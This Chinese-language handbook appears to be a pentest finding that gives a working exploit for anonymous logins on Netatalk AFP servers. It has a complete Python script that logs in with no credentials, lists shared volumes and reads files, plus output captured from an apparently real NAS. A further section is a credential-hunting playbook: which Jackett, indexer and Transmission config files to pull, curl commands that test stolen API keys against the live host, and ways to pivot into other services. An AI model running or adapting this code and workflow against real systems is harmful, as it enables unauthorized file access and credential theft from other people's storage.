# AFP/Netatalk「No User Authent」匿名 UAM 零凭据读取（POC/复现手册 + 凭据猎取实战）

## 0. 一句话结论
afpd 的 UAM 列表里同时启用了 `No User Authent` 时，任何人不需要用户名/口令即可 `FPLogin` 成功，
随后 `FPGetSrvrParms` 会返回全部共享卷，`FPOpenVol` + `FPEnumerateExt2` + `OpenFork`/`ReadExt`
即可枚举目录并完整读出文件内容 —— 属于认证校验控制失效导致的非预期文件系统读（critical）。

NAS 上的共享卷通常就是 `/volume1` 的映射，`docker/` 卷里常见 `jackett/`、`transmission/`、
`mysql/`、业务服务源码 —— 是**零凭据拿应用凭据与部署拓扑**的最高性价比入口：
一次匿名登录即可拿到 Jackett APIKey、容器内绝对路径、服务间调用关系与业务脚本里引用的配置/DB 路径。

## 1. 前置条件
- 目标 `afpd` 对外开放 DSI/TCP（默认 548；实测环境为非标端口，先端口扫描 `548/4700-4800/50000-60000` 区间或从资产测绘结果取）。
- `GetStatus` 回显的 UAM 列表中包含 **`No User Authent`**（这是唯一的"开关"判据；只有 `Cleartxt Passwrd/DHX2/DHCAST128` 时不成立）。
- 执行机能直连目标，**不要走 HTTP/SOCKS 代理**：代理会按行/按块改写或截断 DSI 二进制帧，是最常见的假阴性来源。
- 只读验证：全程只用 GetStatus / OpenSession / GetSrvrParms / FPLogin / OpenVol / EnumerateExt2 / OpenFork / ReadExt / CloseFork，不做写、删、改名。
- 节流：单连接串行，每步间隔 ≥2s（实测 ≥3.3s 更稳），避免触发 afpd 连接数保护。
- 授权边界：只读已挂载卷内部；不做跨卷穿越重试，不拖取超大文件（实测跳过 210MB rar、2~2.7GB ISO）。

## 2. 协议速查（DSI 帧）
请求头 16 字节：`flags(1)=0x00 | cmd(1) | requestID(2,BE) | error/dataOffset(4,BE)=0 | dataLen(4,BE) | reserved(4)=0`
响应头同结构，`error` 字段即 AFP 返回码（有符号 32 位，注意 Python `struct.unpack(">i", h[4:8])`，勿当无符号读）。

| 用途 | DSI cmd | body 关键字节 |
|---|---|---|
| GetStatus | `0x03` | `0f 00` |
| OpenSession | `0x04` | `01 04 00 00 04 00`（= version 1, uam 4, quantum 1024） |
| FPGetSrvrParms | `0x02` | `10 00` |
| FPLogin | `0x02` | `12` + pstring("AFP3.3") + pstring("No User Authent") ← **0x12 后不得有 pad** |
| FPOpenVol | `0x02` | `18 00` + bitmap(2)=`01 20` + pstring(volname) |
| FPEnumerateExt2 | `0x02` | `44 00` + vol_id(2) + did(4)=2 + file_bitmap(2)=`09 40` + dir_bitmap(2)=`01 40` + req_count(2)=300 + start_index(4)=1 + max_size(4)=600000 + name_type(1)=`02` + path_type(1)=`00` |
| OpenFork | `0x02` | `1a 00` + vol_id(2) + did(4)=2 + file_bitmap(2)=`00 00` + access_mode(2)=`00 01`(read) + name_type(1)=`02` + pstring(filename) |
| ReadExt | `0x02` | `3c 00` + fork(2) + offset(8) + count(8) |
| CloseFork | `0x02` | `04 00` + fork(2) |

pstring = 1 字节长度 + 原始字节（**不是** C 字符串，不带 `\0`）。

**返回码语义（实战确认）**
- `-5003` FPBadVersNum：FPLogin 报文在 `0x12` 后多插了 pad 字节（或版本串错）。
- `-5024`：登录前不给卷列表 / 会话未认证。
- `-5009`：ReadExt 请求长度越过文件末尾 —— **数据照样带回**，先 append 再判 err，否则稳定读到 0 字节（典型自坑）。
- `-5018`：路径/权限拒绝（跨卷、越出卷根、卷内无读权限目录）。
- `-5000`：匿名无读权限（文件存在、枚举可见，但 OpenFork 拒绝）。

## 3. 完整探针脚本（python3，零第三方依赖）
```python
#!/usr/bin/env python3
# usage: python3 afp_anon_probe.py <HOST> <PORT> [volume] [file]
import socket, struct, sys, time, hashlib

HOST = sys.argv[1]; PORT = int(sys.argv[2])
WANT_VOL = sys.argv[3] if len(sys.argv) > 3 else None
WANT_FILE = sys.argv[4] if len(sys.argv) > 4 else None
PACE = 2.0

def recvn(s, n):
    b = b""
    while len(b) < n:
        d = s.recv(n - len(b))
        if not d: raise ConnectionError("EOF %d/%d" % (len(b), n))
        b += d
    return b

class DSI:
    def __init__(self):
        self.s = socket.create_connection((HOST, PORT), timeout=20); self.s.settimeout(20); self.rid = 0
    def call(self, cmd, body):
        self.rid += 1
        self.s.sendall(struct.pack(">BBHIII", 0, cmd, self.rid, 0, len(body), 0) + body)
        h = recvn(self.s, 16)
        _, hcmd, _, err, dlen, _ = struct.unpack(">BBHIII", h)
        data = recvn(self.s, dlen) if dlen else b""
        return {"err": err, "dlen": dlen, "data": data}
    def close(self):
        try: self.s.close()
        except Exception: pass

def pstr(x):
    b = x.encode() if isinstance(x, str) else x
    return bytes([len(b)]) + b

def parse_parms(d):
    if len(d) < 5: return {"vol_count": -1, "volumes": []}
    n = d[4]; pos, vols = 5, []
    for _ in range(n):
        pos += 1; ln = d[pos]; pos += 1
        vols.append(d[pos:pos+ln].decode("utf-8", "replace")); pos += ln
    return {"vol_count": n, "volumes": vols}

def decode_records(d):
    if len(d) < 6: return []
    rc = struct.unpack(">H", d[4:6])[0]; pos, out = 6, []
    for _ in range(rc):
        if pos + 4 > len(d): break
        rlen = struct.unpack(">H", d[pos:pos+2])[0]; ftype = d[pos+2]
        base = pos + 4; p, name = base, None
        if p + 2 <= len(d):
            off = struct.unpack(">H", d[p:p+2])[0]; p += 2
            if off > 0 and base + off < len(d):
                ln = d[base+off]; name = d[base+off+1:base+off+1+ln].decode("utf-8", "replace")
        if p + 4 <= len(d): p += 4          # NodeId
        size = struct.unpack(">Q", d[p:p+8])[0] if (ftype != 0x80 and p + 8 <= len(d)) else None
        out.append({"name": name, "type": ftype, "size": size})
        step = rlen if rlen >= 4 else 4
        pos = pos + step + (1 if step % 2 else 0)
    return out

def enum_root(c, vid):
    return c.call(0x02, bytes([0x44,0x00]) + struct.pack(">HIHH", vid, 2, 0x0940, 0x0140) +
                  struct.pack(">HII", 300, 1, 600000) + bytes([0x02,0x00]))

def read_file(c, vid, name, size):
    of = c.call(0x02, bytes([0x1a,0x00]) + struct.pack(">HIHH", vid, 2, 0, 1) + bytes([0x02]) + pstr(name))
    if of["err"] != 0: return {"open_err": of["err"]}
    fork = struct.unpack(">H", of["data"][2:4])[0]
    buf, off = b"", 0
    while True:
        time.sleep(PACE)
        rd = c.call(0x02, bytes([0x3c,0x00]) + struct.pack(">HQQ", fork, off, min(size or 65536, 65536)))
        buf += rd["data"]; off += len(rd["data"])   # ★ 先收数据再判 err：请求超出剩余长度时回 -5009 但数据照样带回
        if not rd["data"] or len(rd["data"]) < 65536 or (size and off >= size): break
    time.sleep(PACE)
    c.call(0x02, bytes([0x04,0x00]) + struct.pack(">H", fork))
    return {"open_err": 0, "bytes": len(buf), "sha256": hashlib.sha256(buf).hexdigest(),
            "head": buf[:200].decode("utf-8", "replace")}

# [1] GetStatus 必须单独开连接：部分 afpd 在 GetStatus 后同一 socket 上收 OpenSession 会直接 RST
g = DSI()
try:
    r = g.call(0x03, bytes([0x0f, 0x00]))
    txt = r["data"].decode("latin-1", "replace")
    print("[1] GetStatus err=%d dlen=%d anon_uam=%s" % (r["err"], r["dlen"], "No User Authent" in txt))
finally:
    g.close()
time.sleep(PACE)

# [2] 对照（也必须单独连接，-5003 后 afpd 会断链）
k = DSI()
try:
    k.call(0x04, struct.pack(">BBI", 1, 4, 1024)); time.sleep(PACE)
    ctl = k.call(0x02, bytes([0x12,0x00]) + pstr("AFP3.3") + pstr("No User Authent"))
    print("[2] control FPLogin(with pad) err=%d（期望 -5003）" % ctl["err"])
finally:
    k.close()
time.sleep(PACE)

c = DSI()
try:
    print("[3] OpenSession", c.call(0x04, struct.pack(">BBI", 1, 4, 1024))); time.sleep(PACE)
    pr = c.call(0x02, bytes([0x10,0x00]))
    print("[4] pre-login parms err=%d %s" % (pr["err"], parse_parms(pr["data"]))); time.sleep(PACE)
    lg = c.call(0x02, bytes([0x12]) + pstr("AFP3.3") + pstr("No User Authent"))
    print("[5] FPLogin(no pad) err=%d dlen=%d" % (lg["err"], lg["dlen"])); time.sleep(PACE)
    po = c.call(0x02, bytes([0x10,0x00])); post = parse_parms(po["data"])
    print("[6] post-login parms err=%d %s" % (po["err"], post)); time.sleep(PACE)
    for vol in post["volumes"]:
        ov = c.call(0x02, bytes([0x18,0x00]) + struct.pack(">H", 0x0120) + pstr(vol))
        vid = struct.unpack(">H", ov["data"][2:4])[0] if ov["err"] == 0 and len(ov["data"]) >= 4 else None
        print("[7] OpenVol %-20s err=%d vol_id=%s" % (vol, ov["err"], vid)); time.sleep(PACE)
        if vid is None or (WANT_VOL and vol != WANT_VOL): continue
        en = enum_root(c, vid); recs = decode_records(en["data"])
        print("    Enumerate err=%d entries=%d" % (en["err"], len(recs)))
        for x in recs[:40]:
            print("      %-40s %s %s" % (x["name"], "DIR" if x["type"] == 0x80 else "FILE", x["size"]))
        time.sleep(PACE)
        tgt = WANT_FILE
        if not tgt:
            cand = [x for x in recs if x["type"] != 0x80 and x["name"] and x["size"] and x["size"] < 1000000]
            tgt = cand[0]["name"] if cand else None
        if tgt:
            size = next((x["size"] for x in recs if x["name"] == tgt), None)
            print("    Read %-24s -> %s" % (tgt, read_file(c, vid, tgt, size))); time.sleep(PACE)
finally:
    c.close()
```

## 4. 实测回显（可作为对照基线）
```
[1] GetStatus err=0 dlen=429 anon_uam=True
    body 明文含：newelegant / Netatalk3.1.12 / AFP2.2,AFPX03,AFP3.1,AFP3.2,AFP3.3,AFP3.4 /
    Cleartxt Passwrd / No User Authent / DHX2 / DHCAST128
[3] OpenSession err=0 data=000400100000020400000080
[4] pre-login parms err=-5024（登录前不给卷列表）
[5] FPLogin(no pad) err=0 dlen=0
[6] post-login parms err=0 {'vol_count': 5, 'volumes': [...]}   # 5 个共享卷
[7] OpenVol <VOL1> err=0 vol_id=5 hex=01200005 000403...
    ... 5 个卷全部 err=0，vol_id 依次 5/4/3/2/1
    Enumerate err=0 entries=10
      #recycle DIR / <subdir> DIR / *.html 1474B / *.rar 210201005B / *.xlsx 32884B,33062B
      .DS_Store 6148B / hello.php 74B / webhook.php 1269B / info.php.disabled 23B
    Read hello.php   -> bytes=74   sha256=c60f029c97a83a924750d1c5109b906fe399b33ba48f7cfb3b246544805ae05e
    Read webhook.php -> bytes=1269 sha256=4c1ee437246025e495f522237951d814ccfffae870e262ac0ab3ea3858f59130
```
判定：`FPLogin err=0` + `vol_count` 从"登录前 -5024 无列表"变为"登录后 5" + 5 卷 `FPOpenVol err=0` + 文件字节数与 sha256 与卷内清单 size 一致 ⇒ 匿名 UAM 生效且可完整读取。

## 5. 实战：从匿名卷里捞应用凭据与部署拓扑（本轮新增，finding 2690）

### 5.1 走法（三步定路径，再定向读文件）

```
docker/  → jackett/ → config/ → Jackett/ → ServerConfig.json     # Jackett 主配置（APIKey / AdminPassword / AllowExternal）
docker/  → media-guard/ → movie_guard.py                         # 业务脚本：TRANS_CREDS / JACKETT_SERVER / JACKETT_SEARCH
docker/  → media-guard/ → subs_catchup.py                        # 业务脚本：NAStool config.yaml + user.db 路径
web/     → info.php.disabled / .DS_Store / index.html            # 探针残留、目录线索
```

**关键手法**：先用 `FPEnumerateExt2` 把 `did` 换成子目录的 node_id 逐级下钻（`docker` vol_id=1 → `jackett` → `config` → `Jackett`），
拿到目标文件的 **node_id 与原始名字节**；再用 `OpenFork(cmd=0x1a, did=父目录 node_id, pstring=原始名字节)` + `ReadExt` 读取。
`OpenFork` 返回体 `[2:4]` 即 fork 号，`ReadExt` 用它 + offset/len 分块读。

### 5.2 命中清单（典型 NAS 目标文件优先级）

| 路径 | 内容 | 危害 |
|---|---|---|
| `docker/jackett/config/Jackett/ServerConfig.json` | `APIKey` 明文、`AdminPassword`（null 表示无口令）、`AllowExternal`、`Port`、`InstanceId` | 直接拿索引器 API；若 `AllowExternal=true` 可外连 |
| `docker/jackett/config/Jackett/Indexers/*.json` | 各 PT 站 cookie/passkey | 账号级凭据 |
| `docker/media-guard/*.py` | 服务间 URL、`TRANS_CREDS` 路径、`JACKETT_SERVER` 路径、读 APIKey 的代码 | 部署拓扑 + 下一跳路径 |
| `docker/media-guard/credentials.json` | Transmission 凭据（实测 **-5000 匿名不可读**） | 存在但无权限 |
| `docker/mysql/conf|data` | my.cnf / 库表空间（实测 **-5018**） | 受 node 级权限封锁 |
| `web/info.php.disabled` | `<?php phpinfo(); ?>` 残留 | 若被改名启用 = 全量 phpinfo |
| `web/.DS_Store` | Finder 窗口状态（只有 WindowBounds，**不含文件名清单**） | 信息有限，别当目录字典 |

### 5.3 凭据验证（拿到就验，各 1 发，只读）

```bash
# Jackett APIKey（把 <KEY> 换成读到的 APIKey）
curl -sS --noproxy '*' -m 15 \
  "http://<HOST>:9117/api/v2.0/indexers/all/results/torznab/api?apikey=<KEY>&t=caps"
# 命中：200 / application/xml / 89B / <error code="100" description="Invalid API Key" />
#   ⇒ 卷内是**旧快照**，现网已轮换（常见结局，别据此判「拿到了也没用」，要顺带看现网是否设置了 AdminPassword）
curl -sS --noproxy '*' -D - -o /dev/null "http://<HOST>:9117/"                 # 301 → /UI/Dashboard
curl -sS --noproxy '*' -D - -o /dev/null "http://<HOST>:9117/UI/Dashboard"     # 302 → /UI/Login?ReturnUrl=...
#   ⇒ 现网已设 AdminPassword，与卷内 AdminPassword=null 不符，双向印证「卷内为旧快照」

# MySQL 是否对外可达（读握手 banner 即可，不做口令尝试）
python3 -c "import socket;s=socket.socket();s.settimeout(8);s.connect(('<HOST>',3306));print(s.recv(128))"
# 超时无 banner ⇒ 无对外监听，凭据链在本入口断
```

### 5.4 卷内旧快照的判据（重要，避免误报）

1. 卷内 `ServerConfig.json` 的 `AdminPassword: null` vs 现网 `/UI/Dashboard` 302 到 `/UI/Login` ⇒ 现网已设口令；
2. 卷内 `updater.txt.2024xxxx`、`log.txt.202407xx` 时间戳落后当前日期一年以上；
3. 用读到的 APIKey 打现网得 `Invalid API Key`。

三条任二成立 = 旧快照。此时应判定为「凭据泄露面成立、但该密钥当前不可用」，并把重点放到：
① 卷内是否有**未轮换**的凭据（PT indexer passkey、Transmission RPC 口令）；
② 业务脚本里引用的**卷外绝对路径**（`/volume1/@appdata/...`）是否可通过其它服务（NAStool API、Jackett 登录页、Transmission RPC）读取。

### 5.5 文件名原始字节（非 UTF-8 名必用）

录入时**不要先解码再编码**，直接用枚举返回的 name_raw：
```
docker/備忘録.txt  → name_raw = b4fab8d5a4e5a5bb2e747874
OpenFork(pstring=name_raw) → err=0 fork=256
ReadExt(err=-5009, dlen=9) → raw e4bda0e5a5bde5978e  = UTF-8「你好嗎」
```
经验：枚举里解析出的 `size` 字段可能因记录对齐解析错误得到 1.5e16 之类的荒谬值，**以实读 dlen 为准**。

## 6. 判据 / 失败常见原因
| 现象 | 含义 / 处理 |
|---|---|
| GetStatus 里没有 `No User Authent` | 目标未启匿名 UAM，本条不成立，别继续试凭据（避免触发锁定） |
| FPLogin 回 **-5003 FPBadVersNum** | 十有八九是 **0x12 后面多插了一个 pad 字节**；`12 00 06 41 46 50 ...` 是错的，必须是 `12 06 41 46 50 ...` |
| FPLogin 回 0 但随后 FPGetSrvrParms 仍报错 / vol_count=0 | UAM 名义启用但无任何共享卷（afp.conf 未配 volume），或会话已被前一条错误命令断开 |
| 同一 socket 上 GetStatus 后 OpenSession 被 RST | 部分 afpd 构建的限制；GetStatus 单独开连接，不要让错误路径污染主会话 |
| -5003/-5024 之后再发命令直接 BrokenPipe | afpd 在错误码后主动断链；对照实验必须单独建连 |
| ReadExt 回 **-5009** 但仍有数据 | 请求 count > 文件剩余长度；**先 append data 再判 err**，否则会稳定读到 0 字节（典型自坑） |
| OpenFork 回 **-5018** | 路径越界（跨卷 / 越出卷根 / 目录被 node 级权限封锁）；**按约束零重试**，记「不可达」即止 |
| OpenFork 回 **-5000** | 匿名无读权限（文件条目可见）；记「存在但不可读」，别反复试 |
| 枚举下钻报错但父目录 err=0 | 该子目录只可列不可进（`-5018` 同族）；换同级目录 |
| 所有请求超时/连接被重置 | 走了代理（http_proxy/ALL_PROXY）或端口不是 AFP；用 `--noproxy '*'` / `trust_env=False` / `ProxyHandler({})` |
| 端口 548 拒绝但主机存活 | afpd 可能监听非标端口；用资产测绘/全端口扫描确认，不要只打 548 |

## 7. 边界（实测未打通）
- `FPOpenVol` 传 `@appstore` / `volume1` / `root` / 随机卷名 → **-5018**（卷不存在/无权）。
- `OpenFork` 传 `..` → **-5025**；传 `../<sibling>/...` → **-5018**；即无法跨卷/向上越出卷根。
  如需继续深入，只在已挂载卷内部递归 `FPEnumerateExt2`（改 did 为子目录 node_id）。
- 实测 `-5018` 清单（父目录枚举均 `err=0`、条目存在，但对子目录 ENUM 一律 `-5018`）：
  `docker/mysql/conf/`、`docker/mysql/data/`、`docker/OneDrive/`、`docker/flaresolver/config/`
  ⇒ **MySQL 数据目录不可列，库名/表空间盘点结果为 0**，别浪费时间重试。
- 匿名 UAM 的权限取决于 afpd 对该 UAM 的映射（通常落 guest/ nobody），只读可读不代表可写；本条只验证"读"。

## 8. 证伪条件
- 相同报文 `12 | 06 "AFP3.3" | 0f "No User Authent"` 返回 err≠0；或
- `FPGetSrvrParms` 在 FPLogin 前后 vol_count 无变化（登录前已可见、登录后仍 0）；
则"匿名 UAM 生效"不成立，本条应判负。

## 9. 关联
- 同 host 的 `NAStool/Werkzeug debug console` 条目（:3003，info-expose，`nastool-3003-werkzeug-debug-console-evalex-secret`）是**不同产品/不同端口/不同弱点**，非重复；本条的读取能力可用于补齐该 NAS 上配置文件类证据。
- 本条的「卷外绝对路径」可直接指向 NAStool 的 `config/config.yaml` 与 `user.db`（业务脚本里明文写着），是把 AFP 读面升级到应用配置面的标准路径。
- 检索关键词：`Netatalk`、`afpd`、`AFP`、`DSI`、`No User Authent`、`FPGetSrvrParms`、`FPOpenVol`、`FPEnumerateExt2`、`OpenFork`、`ReadExt`、`Jackett`、`ServerConfig.json`、`APIKey`。